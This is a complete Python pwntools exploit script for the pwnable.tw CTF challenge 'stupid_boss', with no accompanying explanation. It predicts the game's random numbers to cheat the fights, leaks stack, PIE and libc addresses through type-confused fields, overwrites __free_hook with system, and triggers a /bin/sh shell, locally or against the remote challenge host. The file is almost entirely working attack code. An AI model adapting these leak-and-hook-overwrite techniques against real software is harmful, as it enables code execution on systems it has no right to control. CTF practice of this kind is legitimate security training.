#!/usr/bin/env python3
# stupid_boss full exploit (local): stack leak -> PIE -> libc -> __free_hook=system -> shell
import re, time, struct, traceback, sys
from pwn import *
from ctypes import CDLL

context.arch = 'amd64'
context.log_level = 'warn'
context.timeout = 15

BASE_S = 0x44444444
INC = 4444
libc_c = CDLL('libc.so.6')

REMOTE = '-r' in sys.argv
RUN = '/home/folly/ctf/pwnable.tw/stupid_boss/run'
LIBS = f'.:{RUN}/root/usr/lib/x86_64-linux-gnu:{RUN}/root/lib/x86_64-linux-gnu'

SETVBUF_GOT = 0x20cdd8
SETVBUF_OFF = 0x6fe70
MAIN_OFF = 0x4043
FREE_HOOK = 0x3c57a8
SYSTEM_OFF = 0x45390

skills = {'ASM': 0, 'C': 0, 'Ruby': 0, 'Java': 0, 'Python': 0, 'Javascript': 0}
minions = 0
created = {'trojan': False, 'web': False}

if REMOTE:
    p = remote('chall.pwnable.tw', 10409)
else:
    p = process([f'{RUN}/ld-2.23.so', '--library-path', LIBS, f'{RUN}/stupid'], cwd=RUN)

def ru(marker, t=15, tag=''):
    data = p.recvuntil(marker, timeout=t)
    if isinstance(marker, (tuple, list)):
        ok = any(m in data for m in marker)
    else:
        ok = marker in data
    if not ok:
        raise RuntimeError(f'recvuntil {marker!r} timed out ({tag}); got {data[-300:]!r}')
    if b'Invalid choice' in data:
        raise RuntimeError(f'menu spam during {tag}: {data[-300:]!r}')
    return data

def sd(data, tag=''):
    p.sendline(data)

def pred_minion(n):
    libc_c.srand(BASE_S + INC * n)
    return [libc_c.rand() % 5 for _ in range(5)]

def pred_king(t):
    libc_c.srand(t)
    return libc_c.rand() % 5

def fight():
    global minions
    buf = ru(b'Please enter number 1 :', tag='fight-start')
    is_minion = b'King of the' not in buf
    if is_minion:
        minions += 1
        nums = pred_minion(minions)
    for i in range(5):
        if i > 0:
            ru(f'Please enter number {i+1} :'.encode(), tag=f'round{i+1}')
        if is_minion:
            sd(str((nums[i] + 1) % 5).encode())
        else:
            now = time.time(); t = int(now); frac = now - t
            pref = t + 1 if frac > 0.7 else t
            sd(str((pred_king(pref) + 1) % 5).encode())

def handle_creation(kind):
    log.warning('BOSS CREATION: %s', kind)
    if kind == 'trojan':
        ru(b'Your choice: ', tag='trojan slot1'); sd(b'2')      # C
        ru(b'Ratio: ', tag='trojan ratio1'); sd(b'+')           # stack leak
        ru(b'Your choice: ', tag='C std'); sd(b'1')
        ru(b'Your choice: ', tag='trojan slot2'); sd(b'1')      # ASM
        ru(b'Ratio: ', tag='trojan ratio2'); sd(b'100')
        ru(b'architecture of the ASM: ', tag='arch'); sd(b'x86')
    else:
        ru(b'Your choice: ', tag='web slot1'); sd(b'1')         # Ruby
        ru(b'Ratio: ', tag='web ratio1'); sd(b'100')
        ru(b'version number: ', tag='ruby ver'); sd(b'2.0')
        ru(b'Your choice: ', tag='web slot2'); sd(b'2')         # Java
        ru(b'Ratio: ', tag='web ratio2'); sd(b'100')
        ru(b'version number: ', tag='java ver'); sd(b'2.0')
    created[kind] = True

def after_fight():
    buf = ru((b'* 1. Check status', b'Here comes the stupid bosses'), tag='after-fight')
    for amt, lang in re.findall(rb'You gain (\d+) (\w+) exp', buf):
        skills[lang.decode()] += int(amt)
    if b'Here comes the stupid bosses' in buf:
        line = p.recvline(timeout=5)
        if b'trojan' in line: kind = 'trojan'
        elif b'website' in line: kind = 'web'
        else: raise RuntimeError(f'unknown boss kind: {line!r}')
        handle_creation(kind)
    ru(b'Your choice: ', tag='main-menu')

def dbl(addr):
    return repr(struct.unpack('<d', struct.pack('<Q', addr))[0])

# ---- trojan slot0 = C, slot1 = ASM ----
def read_cstr(addr):
    sd(b'3'); ru(b'<w/t/m> : '); sd(b't')
    ru(b'Your choice: '); sd(b'2')
    ru(b'Your choice: '); sd(b'3')            # C -> Python just_edit
    ru(b'Ratio: '); sd(b'100')
    ru(b'version number: '); sd(dbl(addr).encode())
    ru(b'Your choice: '); sd(b'1')            # ASM -> ASM
    ru(b'Ratio: '); sd(b'100')
    ru(b'architecture of the ASM: '); sd(b'x86')
    ru(b'Your choice: '); sd(b'1')            # show info
    out = ru(b'1. Show project language details', tag='info out')
    ru(b'Your choice: '); sd(b'3')            # back
    ru(b'Your choice: ', tag='main menu')
    m = re.search(rb'C standard version: (.*?)\nLanguage: ASM', out, re.S)
    if not m:
        raise RuntimeError(f'read parse failed: {out!r}')
    return m.group(1)

def read_qword(addr):
    buf = b''
    off = 0
    while off < 8:
        s = read_cstr(addr + off)
        if s:
            take = s[:8 - off]
            buf += take
            off += len(take)
        else:
            buf += b'\x00'
            off += 1
    return struct.unpack('<Q', buf)[0]

def show_trojan():
    ru(b'Your choice: ', tag='proj menu'); sd(b'1', tag='show')
    out = ru(b'1. Show project language details', tag='info out')
    ru(b'Your choice: ', tag='proj menu2'); sd(b'3', tag='back')
    ru(b'Your choice: ', tag='main menu')
    return out

def grind():
    global minions
    ru(b'Your choice: ', tag='first menu')
    while not (created['trojan'] and created['web']):
        if minions > 80: raise RuntimeError('grind cap')
        sd(b'2'); fight(); after_fight()

def find_pie(stack_leak):
    for off in range(-0x100, 0x280, 8):
        addr = stack_leak + off
        s = read_cstr(addr)
        b0b1 = (s + b'\x00\x00')[:2]
        low16 = struct.unpack('<H', b0b1)[0]
        if low16 & 0xfff != MAIN_OFF & 0xfff:
            continue
        # candidate: read bytes 2..5 bytewise
        bs = bytearray()
        for k in range(2, 6):
            sk = read_cstr(addr + k)
            bs.append(sk[0] if sk else 0)
        ptr = low16 | (int.from_bytes(bs, 'little') << 16)
        base = ptr - MAIN_OFF
        if base & 0xfff:
            continue
        magic = read_cstr(base)[:4]
        if magic != b'\x7fELF':
            continue
        log.warning('PIE candidate at leak%+#x ptr=%#x base=%#x', off, ptr, base)
        return base
    raise RuntimeError('PIE not found')

def web_write_chain(free_hook, system):
    sd(b'3'); ru(b'<w/t/m> : '); sd(b'w')
    ru(b'Your choice: '); sd(b'2')            # change
    # slot0 Ruby -> Javascript (incompatible: new L_Javascript, alloc+read)
    ru(b'Your choice: '); sd(b'3')
    ru(b'Ratio: '); sd(b'100')
    ru(b'javascript engine: '); sd(b'A' * 20)
    # slot1 Java -> Java
    ru(b'Your choice: '); sd(b'2')
    ru(b'Ratio: '); sd(b'100')
    ru(b'version number: '); sd(b'2.0')
    # change again: slot0 Javascript -> Java just_edit: %lf writes version = target
    ru(b'Your choice: '); sd(b'2')
    ru(b'Your choice: '); sd(b'2')            # Java
    ru(b'Ratio: '); sd(b'100')
    ru(b'version number: '); sd(dbl(free_hook).encode())
    ru(b'Your choice: '); sd(b'2')            # slot1 Java
    ru(b'Ratio: '); sd(b'100')
    ru(b'version number: '); sd(b'2.0')
    # change again: slot0 Java -> Javascript just_edit: read(0, version, 20)
    ru(b'Your choice: '); sd(b'2')
    ru(b'Your choice: '); sd(b'3')            # Javascript
    ru(b'Ratio: '); sd(b'100')
    ru(b'javascript engine: '); sd(p64(system))
    ru(b'Your choice: '); sd(b'2')            # slot1 Java
    ru(b'Ratio: '); sd(b'100')
    ru(b'version number: '); sd(b'2.0')
    ru(b'Your choice: '); sd(b'3')            # back
    ru(b'Your choice: ', tag='main menu')

def main():
    grind()
    log.warning('BOTH CREATED skills=%s minions=%d', skills, minions)
    # recover stack leak from the trojan C slot ratio
    sd(b'3'); ru(b'<w/t/m> : '); sd(b't')
    out = show_trojan()
    stack_leak = int(re.search(rb'Ratio: (\d+) %', out).group(1))
    log.warning('STACK LEAK %#x', stack_leak)
    pie = find_pie(stack_leak)
    log.warning('PIE BASE %#x', pie)
    setvbuf = read_qword(pie + SETVBUF_GOT)
    libc = setvbuf - SETVBUF_OFF
    if libc & 0xfff:
        raise RuntimeError(f'bad libc base {libc:#x} (setvbuf {setvbuf:#x})')
    log.warning('SETVBUF %#x  LIBC %#x', setvbuf, libc)
    system = libc + SYSTEM_OFF
    free_hook = libc + FREE_HOOK
    web_write_chain(free_hook, system)
    log.warning('WROTE __free_hook=%#x', system)
    # trigger: set long arch on ASM slot, then replace with C -> free(arch) -> system
    sd(b'3'); ru(b'<w/t/m> : '); sd(b't')
    ru(b'Your choice: '); sd(b'2')
    ru(b'Your choice: '); sd(b'2')            # slot0 C
    ru(b'Ratio: '); sd(b'100')
    ru(b'Your choice: '); sd(b'1')            # C std
    ru(b'Your choice: '); sd(b'1')            # slot1 ASM
    ru(b'Ratio: '); sd(b'100')
    ru(b'architecture of the ASM: '); sd(b'/bin/sh;AAAAAAAAAAAA')
    ru(b'Your choice: '); sd(b'3')
    ru(b'Your choice: ', tag='main menu2')
    # trigger change
    sd(b'3'); ru(b'<w/t/m> : '); sd(b't')
    ru(b'Your choice: '); sd(b'2')
    ru(b'Your choice: '); sd(b'2')            # slot0 C
    ru(b'Ratio: '); sd(b'100')
    ru(b'Your choice: '); sd(b'1')            # C std
    ru(b'Your choice: '); sd(b'2')            # slot1 -> C incompatible -> delete -> system
    log.warning('TRIGGERED')
    time.sleep(0.5)
    p.sendline(b'echo PWNED; id; exit')
    time.sleep(0.5)
    print(p.recvrepeat(2).decode('utf-8', 'replace'))

try:
    main()
except Exception:
    traceback.print_exc(); raise
finally:
    p.close()
